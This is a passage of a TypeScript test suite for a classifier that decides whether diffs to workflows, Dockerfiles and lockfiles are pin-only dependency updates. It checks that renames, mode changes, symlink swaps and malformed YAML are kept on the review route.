    `jobs:\r\n  build:\r\n    steps:\r\n      - name: Run the worker's checks # it's pinned\r\n        uses: actions/checkout@v4 # v4\r\n      - run: echo "it's"\r\n`,
    '@v4',
    '@v5',
    true,
  ],
  // A closed quote followed by stray text, or a flow collection left open,
  // is malformed: the file stays on the review route.
  ...[
    `      - name: 'Validate' the worker's inputs\n`,
    `      - name: [Validate the worker's inputs\n`,
    `      - name: "checked":trailing\n`,
    `      - name: [\n          "checked"}\n`,
    `      - name: [Validate] trailing\n`,
  ].map((steps): [string, string, string, string, boolean] => [
    '.github/workflows/ci.yml',
    `jobs:\n  build:\n    steps:\n${steps}      - uses: actions/checkout@v4\n`,
    '@v4',
    '@v5',
    false,
  ]),
  [
    '.github/workflows/ci.yml',
    `\uFEFF"unterminated\njobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\n`,
    '@v4',
    '@v5',
    false,
  ],
  [
    '.github/workflows/ci.yml',
    `\uFEFF"name": Check the worker's inputs\nenv: {"MODE":"quick"}\njobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\n`,
    '@v4',
    '@v5',
    true,
  ],
  [
    '.github/workflows/ci.yml',
    `--- 'jobs\njobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\nx'\n`,
    '@v4',
    '@v5',
    false,
  ],
  // A Dockerfile under a test path builds a runner image; its pin is a dependency.
  [
    'tests/e2e/Dockerfile',
    `FROM mcr.example/playwright:v1.50.0@sha256:${'a'.repeat(64)}\nRUN npm ci \\\n  && npx playwright install\n`,
    'a'.repeat(64),
    'b'.repeat(64),
    true,
  ],
  // `mix.lock` is evaluated as Elixir, so it is not a content-free lockfile.
  [
    'mix.lock',
    '%{\n  "jason": {:hex, :jason, "1.4.0", "abc", [:mix], [], "hexpm", "def"},\n}\n',
    '"1.4.0"',
    '"1.4.1"',
    false,
  ],
];

describe('dependency pin context', () => {
  it('keeps renames and mode transitions on the review route', () => {
    for (const patch of [
      'diff --git a/src/main.js b/package-lock.json\nsimilarity index 100%\nrename from src/main.js\nrename to package-lock.json\n',
      'diff --git a/package-lock.json b/package-lock.json\nold mode 100644\nnew mode 100755\n',
      'diff --git a/vendor/lib b/vendor/renamed\nsimilarity index 100%\nrename from vendor/lib\nrename to vendor/renamed\nindex aaaaaaa..aaaaaaa 160000\n',
      // A lockfile replaced by a symlink: Git prints a delete and an add.
      'diff --git a/pnpm-lock.yaml b/pnpm-lock.yaml\ndeleted file mode 100644\nindex 1111111..0000000\n--- a/pnpm-lock.yaml\n+++ /dev/null\n@@ -1 +0,0 @@\n-lockfileVersion: 1\ndiff --git a/pnpm-lock.yaml b/pnpm-lock.yaml\nnew file mode 120000\nindex 0000000..2222222\n--- /dev/null\n+++ b/pnpm-lock.yaml\n@@ -0,0 +1 @@\n+run.sh\n\\ No newline at end of file\n',
    ]) {
      const report = classifyFiles(parseDiffPatch(patch));
      expect(report.dependencyUpdate).toBe(false);
      expect(report.skip).toBe(false);
    }
  });
  it.each(cases)(
    '%s %s: %s -> %s, pin-only=%s',
    (path, beforeContent, from, to, expected) => {
      const afterContent = beforeContent.replace(from, to);
      const before = beforeContent.split('\n');
      const after = afterContent.split('\n');
      expect(
        isDependencyPinChange({
          path,
          beforeContent,
          afterContent,
          added: 1,
          deleted: 1,
          changedLines: [
            ...before.filter((line) => !after.includes(line)),
            ...after.filter((line) => !before.includes(line)),
          ],
        }),
      ).toBe(expected);
    },
  );
});

describe('pinned range dependency classification', () => {
  const original = process.cwd();
  let directory: string | undefined;
  afterEach(() => {
    process.chdir(original);
    if (directory) rmSync(directory, { recursive: true, force: true });
  });

  it('does not bypass review when Git detects a source-to-lockfile rename', () => {
    directory = mkdtempSync(join(tmpdir(), 'dependency-rename-'));
    process.chdir(directory);
    const git = (...args: string[]) =>
      execFileSync('git', args, {
        encoding: 'utf8',
        stdio: ['pipe', 'pipe', 'pipe'],
      }).trim();
    git('init');
    git('config', 'user.email', 'test@example.com');
    git('config', 'user.name', 'Test');
    writeFileSync('main.js', 'console.log("hello");\n');
    git('add', '.');
    git('-c', 'commit.gpgsign=false', 'commit', '-m', 'base');
    const base = git('rev-parse', 'HEAD');
    git('mv', 'main.js', 'package-lock.json');
    git('-c', 'commit.gpgsign=false', 'commit', '-m', 'rename');
    const report = classifyRange({ base, head: git('rev-parse', 'HEAD') });
    expect(report.dependencyUpdate).toBe(false);
    expect(report.skip).toBe(false);
  });

  it.each(cases)(
    'classifies committed context in %s: %s',
    (path, before, from, to, expected) => {
      directory = mkdtempSync(join(tmpdir(), 'dependency-range-'));
      process.chdir(directory);
      const git = (...args: string[]) =>
        execFileSync('git', args, {
          encoding: 'utf8',
          stdio: ['pipe', 'pipe', 'pipe'],
        }).trim();
      git('init');
      git('config', 'user.email', 'test@example.com');
      git('config', 'user.name', 'Test');
      mkdirSync(dirname(path), { recursive: true });
      writeFileSync(path, before);
      git('add', '.');
      git('-c', 'commit.gpgsign=false', 'commit', '-m', 'base');
      const base = git('rev-parse', 'HEAD');
      writeFileSync(path, before.replace(from, to));
      git('add', '.');
      git('-c', 'commit.gpgsign=false', 'commit', '-m', 'head');
      const head = git('rev-parse', 'HEAD');
      writeFileSync(path, 'uncommitted and irrelevant');
      expect(classifyRange({ base, head }).dependencyUpdate).toBe(expected);
    },
  );
});
